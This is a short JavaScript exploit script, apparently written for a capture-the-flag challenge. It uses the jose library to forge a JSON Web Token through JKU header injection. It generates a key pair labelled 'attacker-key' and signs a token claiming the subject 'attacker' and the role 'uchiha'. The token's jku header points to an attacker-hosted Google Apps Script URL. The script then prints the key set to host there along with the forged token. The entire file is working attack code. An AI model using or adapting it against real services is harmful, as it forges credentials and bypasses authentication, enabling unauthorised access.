import { generateKeyPair, exportJWK, SignJWT } from "jose";

async function run() {
  const { publicKey, privateKey } = await generateKeyPair("RS256");
  const publicJwk = await exportJWK(publicKey);
  publicJwk.use = "sig";
  publicJwk.alg = "RS256";
  publicJwk.kid = "attacker-key";

  const jkuUrl = "https://script.google.com/macros/s/AKfycbyF2lF3IMau9WpQKNH8PVC81Ny_KOiNXCc7RJgIYlNUpHtbBLOPYg-RU4LUQmGaLk2CZw/exec";

  const token = await new SignJWT({ sub: "attacker", role: "uchiha" })
    .setProtectedHeader({ alg: "RS256", kid: "attacker-key", jku: jkuUrl })
    .setIssuedAt()
    .setExpirationTime("2h")
    .sign(privateKey);

  console.log("=== GOOGLE SCRIPT JSON ===");
  console.log(JSON.stringify({ keys: [publicJwk] }, null, 2));
  console.log("=== JWT TOKEN ===");
  console.log(token);
}

run();